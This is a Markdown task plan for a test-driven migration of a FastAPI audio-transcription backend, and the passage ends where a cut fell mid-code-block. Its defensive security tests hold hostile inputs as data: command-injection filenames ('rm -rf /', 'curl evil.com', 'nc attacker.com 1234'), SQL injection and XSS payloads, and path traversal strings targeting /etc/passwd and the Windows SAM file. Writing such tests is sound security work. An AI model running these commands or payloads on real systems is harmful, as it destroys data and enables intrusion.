# HybridRAG TDD Implementation - Detailed Tasks

**Last Updated**: 2025-01-15 22:45 UTC
**Current Status**: ✅ PHASE 0 COMPLETE - Ready for Phase 1
**Implementation Progress**: Pre-Phase 0 + Phase 0 COMPLETE
**Remaining Timeline**: 33 days (Phase 1-8)

---

## How to Use This Document

This document provides a complete task breakdown for the HybridRAG TDD migration. Each task has:
- ⬜ Checkbox for tracking completion
- Clear description of what needs to be done
- Success criteria
- Testing requirements
- Dependencies on other tasks

**Mark tasks complete with ✅ as you finish them.**

---

## Current Status Summary

**✅ PRE-PHASE 0 + PHASE 0 COMPLETE**

Pre-Phase 0 and Phase 0 have been successfully completed. Foundation is ready for Phase 1 implementation.

**Completed**:
- ✅ Pre-Phase 0: Modern FastAPI patterns (0.5 days)
- ✅ Phase 0: Regression test suite (5 days actual, 49 tests)

**Next**: Phase 1 (Feature Flags) - 2 days estimated

**Progress**: 2/9 phases complete (Pre-Phase 0 + Phase 0)

---

## PRE-PHASE 0: Adopt Modern FastAPI Patterns (0.5 days)

**Objective**: Update to latest FastAPI version and adopt modern dependency patterns before beginning TDD implementation.

**Why This is Critical**: Ensures we're building on the latest, most secure foundation with modern best practices. Must be completed before any test writing begins.

**MUST COMPLETE BEFORE PHASE 0 BEGINS**

---

### Task Pre-0.1: Dependency Version Management

✅ **Update requirements.txt for latest versions** [COMPLETE]
- Edit: `backend/requirements.txt`
- Change: `fastapi>=0.118.2` (minimum version, no upper bound)
- Rationale: Use latest FastAPI with modern dependency patterns, allow all future versions
- Verification: Run `pip list | grep fastapi` to confirm version >= 0.118.2

**Success Criteria**:
- requirements.txt shows `fastapi>=0.118.2`
- No upper version bound specified
- Policy documented in comments

**Time Estimate**: 5 minutes

---

### Task Pre-0.2: Install Latest Dependencies

✅ **Upgrade to latest FastAPI and dependencies** [COMPLETE]
```bash
cd backend
pip install --upgrade fastapi
pip install --upgrade -r requirements.txt
```

⬜ **Verify installation**
```bash
pip list | grep fastapi
# Should show: fastapi 0.118.2 or higher
```

⬜ **Document installed versions**
- Record exact versions installed
- Add to implementation notes
- Note in git commit message

**Success Criteria**:
- FastAPI 0.118.2+ installed
- All dependencies upgraded to latest
- Versions documented

**Time Estimate**: 10 minutes

---

### Task Pre-0.3: Adopt Modern Dependency Pattern

⬜ **Update get_db() dependency for modern exception handling**
- File: `backend/dependencies.py`
- Add exception handling with rollback and re-raise
- Document the pattern in code comments

**Required Pattern**:
```python
def get_db() -> Generator[Session, None, None]:
    """
    Database session dependency with modern exception handling.

    Uses the modern FastAPI pattern (0.118.2+) for yield dependencies:
    - Exceptions are properly propagated to FastAPI handlers
    - Transactions are rolled back on errors
    - Sessions are always closed

    Yields:
        Session: SQLAlchemy database session
    """
    db = SessionLocal()
    try:
        yield db
    except Exception:
        # Rollback any pending transaction on error
        db.rollback()
        raise  # Re-raise exception for FastAPI to handle
    finally:
        # Always close the session
        db.close()
```

**Success Criteria**:
- `get_db()` function updated with try-except-finally
- Exception rollback added
- Exception re-raising added
- Docstring updated to explain pattern

**Time Estimate**: 15 minutes

---

### Task Pre-0.4: Verify Database Session Handling

⬜ **Create test endpoint for exception handling verification**
```python
# Temporary test endpoint (will be removed after verification)
@app.get("/test-exception-handling")
def test_exception_handling(db: Session = Depends(get_db)):
    """Test endpoint to verify proper exception handling in dependencies."""
    from backend.models import Conversation

    # Start a transaction
    test_conv = Conversation(title="Test Exception Handling")
    db.add(test_conv)
    db.flush()  # Flush but don't commit

    # Raise exception
    raise HTTPException(status_code=500, detail="Test exception")
```

⬜ **Test exception handling**
```bash
# Start backend
./be_start

# Trigger test endpoint
curl http://localhost:8000/test-exception-handling

# Expected: 500 error returned
# Expected: No test conversation persisted in database
```

⬜ **Verify results**
- Exception properly raised (500 error)
- Transaction rolled back (no test data in DB)
- Exception logged by FastAPI
- No memory leaks in connection pool

⬜ **Remove test endpoint**
- Delete test endpoint after verification
- Clean up any test data

**Success Criteria**:
- Test endpoint created and tested
- Exception properly propagated
- Transaction rollback verified
- No data persistence on error
- Test endpoint removed after verification

**Time Estimate**: 30 minutes

---

### Task Pre-0.5: Update Documentation

⬜ **Update CLAUDE.md with version policy**
- Add section on dependency version policy
- Document FastAPI modern pattern requirement
- Explain philosophy: latest versions unless incompatibility

⬜ **Verify backend startup**
```bash
# Start backend
./be_start

# Test health endpoints
curl http://localhost:8000/
curl http://localhost:8000/health
```

**Success Criteria**:
- CLAUDE.md updated with version policy
- Backend starts without errors
- Health endpoints respond correctly
- All existing functionality works

**Time Estimate**: 15 minutes

---

### Task Pre-0.6: Run Existing Test Suite

⬜ **Run all existing tests with new FastAPI version**
```bash
cd backend
pytest tests/ -v
```

⬜ **Verify test results**
- All tests pass
- No new failures
- No deprecation warnings

⬜ **Fix any failing tests**
- If any tests fail due to FastAPI update, fix them
- Document changes made
- Ensure compatibility maintained

**Success Criteria**:
- All existing tests pass
- No regressions introduced
- Test suite compatible with latest FastAPI

**Time Estimate**: 30 minutes (assuming no failures)

---

### Pre-Phase 0 Completion Checklist

**Before proceeding to Phase 0, verify:**
- [ ] FastAPI >= 0.118.2 installed (latest version)
- [ ] requirements.txt updated with `fastapi>=0.118.2`
- [ ] `get_db()` dependency uses modern exception handling pattern
- [ ] Database session rollback verified under exception conditions
- [ ] Exception propagation to FastAPI handlers verified
- [ ] All existing tests pass with new FastAPI version
- [ ] Documentation updated (CLAUDE.md, context docs)
- [ ] Backend starts and runs correctly
- [ ] Health checks respond correctly

**Total Time Estimate**: 0.5 days (3-4 hours)

**Next Step**: Proceed to Phase 0 - Regression Test Suite

---

## PHASE 0: Regression Test Suite (5 days) - FOUNDATION

**Objective**: Create comprehensive safety net before ANY implementation changes

**Why This Phase is Critical**: These tests document current system behavior and will catch any breaking changes in future phases. Without this foundation, we risk breaking existing features without knowing.

**DO NOT SKIP THIS PHASE**: Cannot proceed to Phase 1 until 100% complete.

---

### Task 0.1: Create Test Directory Structure

⬜ **Create test directories**
```bash
cd /home/ionut/16-transcripter/backend
mkdir -p tests/test_api_contracts
mkdir -p tests/test_security
mkdir -p tests/test_dual_mode
mkdir -p tests/test_migrations
mkdir -p tests/test_performance
```

**Success Criteria**:
- All directories created
- No files inside yet (empty directories)

**Time Estimate**: 5 minutes

---

### Task 0.2: API Contract Tests - Setup

⬜ **Create test file**: `tests/test_api_contracts/test_all_endpoints.py`

**Content Structure**:
```python
"""
API Contract Tests - All 27 Endpoints

Tests that all existing API endpoints:
- Respond with correct status codes
- Return valid response schemas
- Handle errors appropriately
- Maintain backwards compatibility
"""

import pytest
from fastapi.testclient import TestClient
from main import app

client = TestClient(app)

# Test fixtures here
```

**Success Criteria**:
- File created
- Imports work
- Test client initialized

**Time Estimate**: 15 minutes

---

### Task 0.3: API Contract Tests - System Endpoints (2 tests)

⬜ **Test GET / (API root)**
```python
def test_api_root():
    """Test API root endpoint returns welcome message"""
    response = client.get("/")
    assert response.status_code == 200
    assert "message" in response.json()
```

⬜ **Test GET /health (liveness probe)**
```python
def test_health_liveness():
    """Test liveness probe returns healthy status"""
    response = client.get("/health")
    assert response.status_code == 200
    assert response.json()["status"] == "healthy"
```

**Success Criteria**:
- Both tests pass
- Cover 2 of 27 endpoints

**Time Estimate**: 30 minutes

---

### Task 0.4: API Contract Tests - Conversation Endpoints (11 tests)

⬜ **Test GET /conversations/** (list)
```python
def test_list_conversations():
    """Test listing conversations with pagination"""
    response = client.get("/conversations/")
    assert response.status_code == 200
    assert "items" in response.json()
    assert "total" in response.json()
```

⬜ **Test GET /conversations/{id}** (detail)
⬜ **Test POST /conversations/upload_audio** (file upload)
⬜ **Test POST /conversations/upload_audio_url** (URL upload)
⬜ **Test POST /conversations/upload_youtube** (YouTube upload)
⬜ **Test POST /conversations/{id}/regenerate** (re-transcribe)
⬜ **Test POST /conversations/{id}/summarize** (generate summary)
⬜ **Test POST /conversations/{id}/regenerate_title** (regenerate title)
⬜ **Test POST /conversations/{id}/regenerate_summary** (regenerate summary)
⬜ **Test POST /conversations/{id}/save-to-gdrive** (export)
⬜ **Test DELETE /conversations/{id}** (delete conversation)

**Success Criteria**:
- All 11 tests pass
- Cover all conversation endpoints
- Test both success and error cases
- Validate response schemas

**Time Estimate**: 3 hours

---

### Task 0.5: API Contract Tests - Speaker Endpoints (3 tests)

⬜ **Test PUT /conversations/{id}/speakers** (rename speaker)
```python
def test_rename_speaker(conversation_with_speakers):
    """Test renaming speaker updates friendly_name"""
    conv_id = conversation_with_speakers.id
    speaker_id = conversation_with_speakers.speakers[0].id

    response = client.put(
        f"/conversations/{conv_id}/speakers",
        json={
            "speaker_id": speaker_id,
            "friendly_name": "John Doe"
        }
    )

    assert response.status_code == 200
    assert response.json()["friendly_name"] == "John Doe"
```

⬜ **Test POST /conversations/{id}/speakers/{source_id}/merge** (merge speakers)
⬜ **Test DELETE /conversations/{id}/speakers/{id}** (delete speaker)

**Success Criteria**:
- All 3 tests pass
- Cover all speaker endpoints
- Test segment reassignment on merge
- Test cascade delete

**Time Estimate**: 1.5 hours

---

### Task 0.6: API Contract Tests - Segment Endpoints (2 tests)

⬜ **Test POST /conversations/{id}/segments/{segment_id}/reassign** (reassign segment)
⬜ **Test DELETE /conversations/{id}/segments/{segment_id}** (delete segment)

**Success Criteria**:
- Both tests pass
- Test segment reassignment
- Test cascade effects

**Time Estimate**: 1 hour

---

### Task 0.7: API Contract Tests - Tag Endpoints (8 tests)

⬜ **Test GET /tags** (list all tags)
⬜ **Test POST /tags/** (create tag)
⬜ **Test PATCH /tags/{id}** (update tag)
⬜ **Test DELETE /tags/{id}** (delete tag)
⬜ **Test GET /conversations/{id}/tags** (get conversation tags)
⬜ **Test POST /conversations/{id}/tags** (assign tags)
⬜ **Test DELETE /conversations/{id}/tags/{tag_id}** (remove tag)
⬜ **Test GET /tags/{id}/conversations** (get tagged conversations)

**Success Criteria**:
- All 8 tests pass
- Test hierarchical tag relationships
- Test special tag constraints (Root, Uncategorized)

**Time Estimate**: 2 hours

---

### Task 0.8: API Contract Tests - Health Check Endpoint (1 test)

⬜ **Test GET /health/ready** (readiness probe)
```python
def test_health_readiness():
    """Test readiness probe checks dependencies"""
    response = client.get("/health/ready")
    assert response.status_code == 200
    data = response.json()
    assert data["status"] == "ready"
    assert "database" in data
    assert "models" in data
```

**Success Criteria**:
- Test passes
- Covers readiness probe
- Total: 27 of 27 endpoints tested

**Time Estimate**: 30 minutes

---

### Task 0.9: Security Tests - Baseline Security

⬜ **Create test file**: `tests/test_security/test_baseline_security.py`

**Content Structure**:
```python
"""
Baseline Security Tests

Tests for common web vulnerabilities:
- SQL injection
- XSS (Cross-Site Scripting)
- Path traversal
- Command injection
- File upload security
- Secrets management
"""

import pytest
from fastapi.testclient import TestClient
from main import app

client = TestClient(app)
```

**Success Criteria**:
- File created
- Imports work

**Time Estimate**: 15 minutes

---

### Task 0.10: Security Tests - SQL Injection

⬜ **Test SQL injection in query parameters**
```python
def test_sql_injection_query_params():
    """Test SQL injection attempts in query parameters are blocked"""
    malicious_queries = [
        "1' OR '1'='1",
        "1; DROP TABLE conversations--",
        "1' UNION SELECT * FROM users--"
    ]

    for query in malicious_queries:
        response = client.get(f"/conversations/?search={query}")
        # Should either sanitize or return error, not execute SQL
        assert response.status_code in [200, 400]
        # If 200, should return no results or sanitized results
        # Should NOT drop tables or return unauthorized data
```

⬜ **Test SQL injection in request body**
⬜ **Test SQL injection in path parameters**

**Success Criteria**:
- All tests pass
- SQL injection attempts blocked or sanitized
- No database modifications occur

**Time Estimate**: 1.5 hours

---

### Task 0.11: Security Tests - XSS Prevention

⬜ **Test XSS in conversation titles**
```python
def test_xss_in_title():
    """Test XSS payloads in titles are sanitized"""
    xss_payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')"
    ]

    for payload in xss_payloads:
        response = client.post(
            "/conversations/upload_audio",
            files={"file": ("test.wav", b"fake audio", "audio/wav")},
            data={"title": payload}
        )

        # Title should be sanitized in response
        if response.status_code == 200:
            title = response.json().get("title", "")
            assert "<script>" not in title
            assert "onerror=" not in title
            assert "javascript:" not in title
```

⬜ **Test XSS in speaker names**
⬜ **Test XSS in tag names**
⬜ **Test XSS in transcript text**

**Success Criteria**:
- All tests pass
- XSS payloads sanitized
- HTML entities encoded properly

**Time Estimate**: 1.5 hours

---

### Task 0.12: Security Tests - Path Traversal

⬜ **Test path traversal in file downloads**
```python
def test_path_traversal_file_download():
    """Test path traversal attempts in file operations are blocked"""
    malicious_paths = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",
        "....//....//....//etc/passwd"
    ]

    for path in malicious_paths:
        # Attempt to access files outside upload directory
        # Exact endpoint depends on implementation
        # This is a placeholder - adjust to actual endpoints
        response = client.get(f"/files/{path}")

        # Should return 400/403/404, not 200
        assert response.status_code in [400, 403, 404]
```

**Success Criteria**:
- Test passes
- Path traversal attempts blocked
- Cannot access files outside designated directories

**Time Estimate**: 1 hour

---

### Task 0.13: Security Tests - Command Injection

⬜ **Test command injection in file processing**
```python
def test_command_injection_file_processing():
    """Test command injection via filenames is prevented"""
    malicious_filenames = [
        "audio.wav; rm -rf /",
        "audio.wav && curl evil.com",
        "audio.wav | nc attacker.com 1234"
    ]

    for filename in malicious_filenames:
        response = client.post(
            "/conversations/upload_audio",
            files={"file": (filename, b"fake audio", "audio/wav")}
        )

        # Should sanitize filename or reject
        assert response.status_code in [200, 400]
        # Commands should not be executed
```

**Success Criteria**:
- Test passes
- Command injection blocked
- System commands not executed

**Time Estimate**: 1 hour

---

### Task 0.14: Security Tests - File Upload Security

⬜ **Test file type validation**
```python
def test_file_upload_type_validation():
    """Test only allowed file types can be uploaded"""
    invalid_files = [
        ("malware.exe", "application/x-msdownload"),
        ("script.php", "application/x-php"),
        ("shell.sh", "application/x-sh")
    ]

    for filename, mimetype in invalid_files:
        response = client.post(
            "/conversations/upload_audio",
            files={"file": (filename, b"fake content", mimetype)}
        )

        # Should reject invalid file types
        assert response.status_code == 400
```

⬜ **Test file size limits**
```python
def test_file_upload_size_limit():
    """Test file size limits are enforced"""
    # Create large fake file (e.g., 2GB)
    large_file = b"x" * (2 * 1024 * 1024 * 1024)

    response = client.post(
        "/conversations/upload_audio",
        files={"file": ("huge.wav", large_file, "audio/wav")}
    )

    # Should reject files over size limit
    assert response.status_code == 413  # Payload Too Large
```

⬜ **Test file content validation (magic bytes)**

**Success Criteria**:
- All tests pass
- Only valid audio files accepted
- Size limits enforced
- Magic byte validation works

**Time Estimate**: 2 hours

---

### Task 0.15: Security Tests - Secrets Management

⬜ **Test API keys not exposed in responses**
```python
def test_api_keys_not_in_responses():
    """Test API keys and secrets not leaked in API responses"""
    # Create conversation that might trigger API calls
    response = client.get("/conversations/")

    response_text = str(response.json())

    # Check for common secret patterns
    assert "OPENAI_API_KEY" not in response_text
    assert "HF_TOKEN" not in response_text
    assert "sk-" not in response_text  # OpenAI key prefix
    assert "hf_" not in response_text  # HuggingFace token prefix
```

⬜ **Test environment variables not exposed**
⬜ **Test database credentials not in error messages**

**Success Criteria**:
- All tests pass
- No secrets in API responses
- No secrets in error messages
- Environment variables protected

**Time Estimate**: 1 hour

---

### Task 0.16: Dual-Mode Comparison Framework

⬜ **Create test file**: `tests/test_dual_mode/test_comparison_framework.py`

**Content Structure**:
```python
"""
Dual-Mode Comparison Framework

Base classes and utilities for comparing legacy and HybridRAG modes.
"""

import pytest
from typing import Any, Dict

class DualModeTestBase:
    """Base class for dual-mode comparison tests"""

    def run_in_legacy_mode(self, func, *args, **kwargs):
        """Run function in legacy mode"""
        # Set HYBRIDRAG_ENABLED=false
        pass

    def run_in_hybridrag_mode(self, func, *args, **kwargs):
        """Run function in HybridRAG mode"""
        # Set HYBRIDRAG_ENABLED=true
        pass

    def assert_responses_equivalent(self, legacy_resp, hybridrag_resp):
        """Assert two responses are functionally equivalent"""
        pass

    def assert_results_same_ids(self, legacy_results, hybridrag_results):
        """Assert result sets contain same conversation IDs"""
        pass
```

⬜ **Implement `DualModeTestBase` class**
⬜ **Implement `assert_responses_equivalent()` method**
⬜ **Implement `assert_results_same_ids()` method**
⬜ **Implement mode-switching helper methods**

**Success Criteria**:
- Framework classes implemented
- Helper methods work correctly
- Can switch between modes
- Comparison assertions work

**Time Estimate**: 3 hours

---

### Task 0.17: Dual-Mode Comparison Tests - Example

⬜ **Create example comparison test**
```python
def test_search_parity_example():
    """
    Example comparison test showing how to verify
    legacy and HybridRAG return equivalent results.

    NOTE: This test will fail until search is implemented.
    It's here to demonstrate the pattern.
    """
    pytest.skip("Search not implemented yet - example only")

    query = "meeting about budget"

    # Run in legacy mode
    legacy_results = search_legacy(query)

    # Run in HybridRAG mode
    hybridrag_results = search_hybridrag(query)

    # Compare results (order may differ)
    assert set(legacy_results.ids) == set(hybridrag_results.ids)
```

**Success Criteria**:
- Example test created
- Demonstrates comparison pattern
- Marked as skipped (will be used later)

**Time Estimate**: 30 minutes

---

### Task 0.18: Migration Testing Framework

⬜ **Create test file**: `tests/test_migrations/test_migration_framework.py`

**Content Structure**:
```python
"""
Migration Testing Framework

Utilities for testing database migrations safely.
"""

import pytest
from sqlalchemy import inspect
from database import engine

def get_table_names():
    """Get list of all table names in database"""
    inspector = inspect(engine)
    return inspector.get_table_names()

def get_table_columns(table_name):
    """Get list of columns for a table"""
    inspector = inspect(engine)
    return [col['name'] for col in inspector.get_columns(table_name)]

def count_rows(table_name):
    """Count rows in a table"""
    pass

def backup_database():
    """Create database backup before migration"""
    pass

def restore_database():
    """Restore database from backup"""
    pass
```

⬜ **Implement `get_table_names()`**
⬜ **Implement `get_table_columns()`**
⬜ **Implement `count_rows()`**
⬜ **Implement `backup_database()`**
⬜ **Implement `restore_database()`**

**Success Criteria**:
- Framework functions implemented
- Can inspect database schema
- Can backup/restore database
- Helper functions work correctly

**Time Estimate**: 2 hours

---

### Task 0.19: Migration Tests - Idempotency

⬜ **Create idempotency test template**
```python
def test_migration_idempotent_template():
    """
    Template for testing migration idempotency.

    NOTE: This will be implemented per-migration in Phase 2.
    This is the template showing the pattern.
    """
    pytest.skip("Template only - implement per-migration")

    # Backup database
    backup_database()

    # Run migration first time
    run_migration("migration_name")

    # Verify schema correct
    assert table_exists("new_table")
    assert column_exists("table", "new_column")

    # Run migration second time (should not error)
    run_migration("migration_name")

    # Schema still correct
    assert table_exists("new_table")
    assert column_exists("table", "new_column")

    # Restore database
    restore_database()
```

**Success Criteria**:
- Template created
- Pattern documented
- Marked as template (skip for now)

**Time Estimate**: 30 minutes

---

### Task 0.20: Migration Tests - Data Preservation

⬜ **Create data preservation test template**
```python
def test_migration_preserves_data_template():
    """
    Template for testing migrations preserve existing data.

    NOTE: This will be implemented per-migration in Phase 2.
    """
    pytest.skip("Template only - implement per-migration")

    # Count rows before migration
    conversations_before = count_rows("conversations")
    speakers_before = count_rows("speakers")
    segments_before = count_rows("transcript_segments")

    # Run migration
    run_migration("migration_name")

    # Count rows after migration
    conversations_after = count_rows("conversations")
    speakers_after = count_rows("speakers")
    segments_after = count_rows("transcript_segments")

    # Verify no data loss
    assert conversations_before == conversations_after
    assert speakers_before == speakers_after
    assert segments_before == segments_after
```

**Success Criteria**:
- Template created
- Pattern documented
- Ready for use in Phase 2

**Time Estimate**: 30 minutes

---

### Task 0.21: Performance Baseline Tests

⬜ **Create test file**: `tests/test_performance/test_baseline_benchmarks.py`

**Content Structure**:
```python
"""
Performance Baseline Benchmarks

Establish performance baselines for current system.
Future phases will compare against these baselines.
"""

import pytest
import time
from fastapi.testclient import TestClient
from main import app

client = TestClient(app)

@pytest.mark.benchmark
def test_list_conversations_performance():
    """Benchmark listing conversations"""
    start = time.time()
    response = client.get("/conversations/")
    elapsed = time.time() - start

    assert response.status_code == 200
    assert elapsed < 1.0  # Should complete in < 1 second

    print(f"List conversations: {elapsed:.3f}s")
```

⬜ **Test conversation list performance**
⬜ **Test conversation detail performance**
⬜ **Test transcription performance**
⬜ **Test summarization performance**
⬜ **Test search performance (when implemented)**

**Success Criteria**:
- Baseline benchmarks created
- Current performance documented
- Acceptable thresholds defined

**Time Estimate**: 2 hours

---

### Task 0.22: Phase 0 Verification

⬜ **Run all Phase 0 tests**
```bash
pytest backend/tests/test_api_contracts/ -v
pytest backend/tests/test_security/ -v
pytest backend/tests/test_dual_mode/ -v
pytest backend/tests/test_migrations/ -v
pytest backend/tests/test_performance/ -v
```

⬜ **Verify 100% endpoint coverage**
```bash
# All 27 endpoints tested:
# - 2 system endpoints
# - 11 conversation endpoints
# - 3 speaker endpoints
# - 2 segment endpoints
# - 8 tag endpoints
# - 1 health check endpoint
```

⬜ **Verify coverage maintained**
```bash
pytest backend/tests/ --cov=backend --cov-report=html --cov-fail-under=82
```

⬜ **Generate coverage report**
```bash
open htmlcov/index.html
```

⬜ **Document baseline metrics**
- Test count: ~50+ tests
- Coverage: ≥82%
- Endpoint coverage: 27/27 (100%)
- Security tests: 12+
- Performance baselines: 5+

**Success Criteria**:
- All tests pass (100%)
- Coverage ≥82%
- All 27 endpoints covered
- No new dependencies
- Ready to proceed to Phase 1

**Time Estimate**: 1 hour

---

### Phase 0 Summary

**Total Tasks**: 22
**Estimated Time**: 5 days
**Test Files Created**: 6
**Tests Written**: ~50+
**Endpoint Coverage**: 27/27 (100%)

**Deliverables**:
- ✅ `test_api_contracts/test_all_endpoints.py` (27 endpoint tests)
- ✅ `test_security/test_baseline_security.py` (12+ security tests)
- ✅ `test_dual_mode/test_comparison_framework.py` (framework + example)
- ✅ `test_migrations/test_migration_framework.py` (framework + templates)
- ✅ `test_performance/test_baseline_benchmarks.py` (5+ benchmarks)

**Phase 0 Complete When**:
- All 22 tasks checked off (✅)
- All tests pass
- Coverage ≥82%
- Baseline metrics documented

**STOP**: Do not proceed to Phase 1 until Phase 0 is 100% complete.

---

## PHASE 1: Feature Flags (2 days) - TDD CYCLE 1

**Objective**: Implement dual-mode infrastructure with feature flag support

**TDD Cycle**: RED → GREEN → REFACTOR

---

### Task 1.1: RED - Write Feature Flag Tests

⬜ **Create test file**: `tests/test_feature_flags.py`

⬜ **Test default flag value is false**
```python
def test_hybridrag_flag_default_false():
    """Test HYBRIDRAG_ENABLED defaults to False"""
    from config import get_settings

    settings = get_settings()
    assert settings.hybridrag_enabled is False
```

⬜ **Test flag can be set via environment**
```python
def test_hybridrag_flag_from_env(monkeypatch):
    """Test HYBRIDRAG_ENABLED can be set via environment"""
    monkeypatch.setenv("HYBRIDRAG_ENABLED", "true")

    from config import get_settings
    settings = get_settings()

    assert settings.hybridrag_enabled is True
```

⬜ **Test response includes mode header (legacy)**
```python
def test_response_includes_mode_header_legacy():
    """Test API responses include X-Mode header in legacy mode"""
    response = client.get("/conversations/")

    assert response.status_code == 200
    assert "X-Mode" in response.headers
    assert response.headers["X-Mode"] == "legacy"
```

⬜ **Test response includes mode header (HybridRAG)**
```python
def test_response_includes_mode_header_hybridrag(monkeypatch):
    """Test API responses include X-Mode header in HybridRAG mode"""
    monkeypatch.setenv("HYBRIDRAG_ENABLED", "true")

    response = client.get("/conversations/")

    assert response.status_code == 200
    assert "X-Mode" in response.headers
    assert response.headers["X-Mode"] == "hybridrag"
```

⬜ **Test cannot override flag via API (security)**
```python
def test_cannot_override_flag_via_api():
    """Test feature flag cannot be changed via API request"""
    # Attempt to override via header
    response = client.get(
        "/conversations/",
        headers={"X-Override-Mode": "hybridrag"}
    )

    # Should still be in legacy mode
    assert response.headers["X-Mode"] == "legacy"

    # Attempt to override via query param
    response = client.get("/conversations/?mode=hybridrag")

    # Should still be in legacy mode
    assert response.headers["X-Mode"] == "legacy"
```

**Success Criteria**:
- All 5 tests written
- All tests FAIL (RED phase)
- Ready to implement

**Time Estimate**: 1.5 hours

---

### Task 1.2: GREEN - Implement Feature Flags

⬜ **Modify `backend/config.py`**
```python
from pydantic_settings import BaseSettings

class Settings(BaseSettings):
    # Existing settings...

    # HybridRAG Feature Flag
    hybridrag_enabled: bool = False

    class Config:
        env_file = ".env"
```

⬜ **Create `backend/services/feature_flags.py`**
```python
"""Feature flag service for managing application modes"""

from config import get_settings

def is_hybridrag_enabled() -> bool:
    """Check if HybridRAG mode is enabled"""
    settings = get_settings()
    return settings.hybridrag_enabled

def get_current_mode() -> str:
    """Get current application mode"""
    return "hybridrag" if is_hybridrag_enabled() else "legacy"
```

⬜ **Create `backend/middleware/feature_flag_middleware.py`**
```python
"""Middleware to add mode header to all responses"""

from fastapi import Request
from starlette.middleware.base import BaseHTTPMiddleware
from services.feature_flags import get_current_mode

class FeatureFlagMiddleware(BaseHTTPMiddleware):
    async def dispatch(self, request: Request, call_next):
        response = await call_next(request)

        # Add X-Mode header to response
        mode = get_current_mode()
        response.headers["X-Mode"] = mode

        return response
```

⬜ **Register middleware in `backend/main.py`**
```python
from middleware.feature_flag_middleware import FeatureFlagMiddleware

# Add middleware
app.add_middleware(FeatureFlagMiddleware)
```

⬜ **Modify `./start` script to parse `--new` flag**
```bash
#!/bin/bash

# Parse arguments
HYBRIDRAG_MODE=false
for arg in "$@"; do
    if [ "$arg" == "--new" ]; then
        HYBRIDRAG_MODE=true
    fi
done

# Set environment variable
export HYBRIDRAG_ENABLED=$HYBRIDRAG_MODE

# Start backend and frontend
# ... existing logic ...
```

**Success Criteria**:
- All files created/modified
- Tests now PASS (GREEN phase)
- No breaking changes to existing functionality

**Time Estimate**: 2 hours

---

### Task 1.3: REFACTOR - Clean Up and Optimize

⬜ **Extract constants**
```python
# services/feature_flags.py

MODE_LEGACY = "legacy"
MODE_HYBRIDRAG = "hybridrag"

def get_current_mode() -> str:
    return MODE_HYBRIDRAG if is_hybridrag_enabled() else MODE_LEGACY
```

⬜ **Add type hints**
⬜ **Add docstrings**
⬜ **Add logging**
```python
import logging

logger = logging.getLogger(__name__)

def is_hybridrag_enabled() -> bool:
    settings = get_settings()
    enabled = settings.hybridrag_enabled

    logger.info(f"HybridRAG mode: {'enabled' if enabled else 'disabled'}")

    return enabled
```

⬜ **Run tests again**
```bash
pytest backend/tests/test_feature_flags.py -v
```

**Success Criteria**:
- All tests still pass (GREEN maintained)
- Code is cleaner
- Type hints added
- Logging added

**Time Estimate**: 1 hour

---

### Task 1.4: Phase 1 Verification

⬜ **Run all tests (both modes)**
```bash
# Legacy mode
HYBRIDRAG_ENABLED=false pytest backend/tests/ -v

# HybridRAG mode
HYBRIDRAG_ENABLED=true pytest backend/tests/ -v
```

⬜ **Verify coverage maintained**
```bash
pytest backend/tests/ --cov=backend --cov-fail-under=82
```

⬜ **Test ./start script**
```bash
# Legacy mode
./start
# Verify X-Mode header is "legacy"

# HybridRAG mode
./start --new
# Verify X-Mode header is "hybridrag"
```

⬜ **Commit changes**
```bash
git add .
git commit -m "Phase 1: Implement feature flags for dual-mode operation"
```

**Success Criteria**:
- All tests pass in both modes
- Coverage ≥82%
- `./start` and `./start --new` work correctly
- Changes committed to feature branch

**Time Estimate**: 1 hour

---

### Phase 1 Summary

**Total Tasks**: 4
**Estimated Time**: 2 days
**TDD Cycles**: 1 (RED-GREEN-REFACTOR)
**Files Created**: 3
**Files Modified**: 3
**Tests Added**: 5

**Deliverables**:
- ✅ Feature flag configuration in `config.py`
- ✅ Feature flag service
- ✅ Feature flag middleware
- ✅ Modified `./start` script
- ✅ 5 passing tests

**Phase 1 Complete When**:
- All 4 tasks checked off (✅)
- All tests pass (both modes)
- Coverage ≥82%
- Can switch between modes via `--new` flag

---

## PHASE 2: Database Schema (3 days) - TDD CYCLE 2

**Objective**: Add embedding storage tables without breaking existing data

**TDD Cycle**: RED → GREEN → REFACTOR

---

### Task 2.1: RED - Write Migration Tests

⬜ **Create test file**: `tests/test_migrations/test_add_embeddings_tables.py`

⬜ **Test schema validation**
```python
def test_embedding_tables_exist():
    """Test embedding tables are created"""
    tables = get_table_names()

    assert "conversation_embeddings" in tables
    assert "segment_embeddings" in tables
```

⬜ **Test table columns correct**
```python
def test_conversation_embeddings_columns():
    """Test conversation_embeddings has correct columns"""
    columns = get_table_columns("conversation_embeddings")

    assert "id" in columns
    assert "conversation_id" in columns
    assert "embedding" in columns
    assert "embedding_model" in columns
    assert "created_at" in columns

def test_segment_embeddings_columns():
    """Test segment_embeddings has correct columns"""
    columns = get_table_columns("segment_embeddings")

    assert "id" in columns
    assert "segment_id" in columns
    assert "embedding" in columns
    assert "embedding_model" in columns
    assert "created_at" in columns
```

⬜ **Test foreign key constraints**
```python
def test_foreign_key_constraints():
    """Test foreign keys are properly set up"""
    # Test conversation_embeddings -> conversations
    # Test segment_embeddings -> transcript_segments
    pass
```

⬜ **Test data preservation**
```python
def test_migration_preserves_existing_data():
    """Test existing data is not lost during migration"""
    # Count rows before migration
    conversations_before = count_rows("conversations")
    speakers_before = count_rows("speakers")
    segments_before = count_rows("transcript_segments")

    # Run migration
    run_migration("add_embeddings_tables")

    # Count rows after migration
    conversations_after = count_rows("conversations")
    speakers_after = count_rows("speakers")
    segments_after = count_rows("transcript_segments")

    # Verify no data loss
    assert conversations_before == conversations_after
    assert speakers_before == speakers_after
    assert segments_before == segments_after
```

⬜ **Test idempotency**
```python
def test_migration_idempotent():
    """Test migration can run multiple times safely"""
    # Run migration first time
    run_migration("add_embeddings_tables")
    assert "conversation_embeddings" in get_table_names()

    # Run migration second time (should not error)
    run_migration("add_embeddings_tables")
    assert "conversation_embeddings" in get_table_names()
```

⬜ **Test rollback**
```python
def test_migration_rollback():
    """Test migration can be rolled back"""
    # Run migration
    run_migration("add_embeddings_tables")
    assert "conversation_embeddings" in get_table_names()

    # Rollback
    rollback_migration("add_embeddings_tables")
    assert "conversation_embeddings" not in get_table_names()
```

⬜ **Test embeddings not exposed (security)**
```python
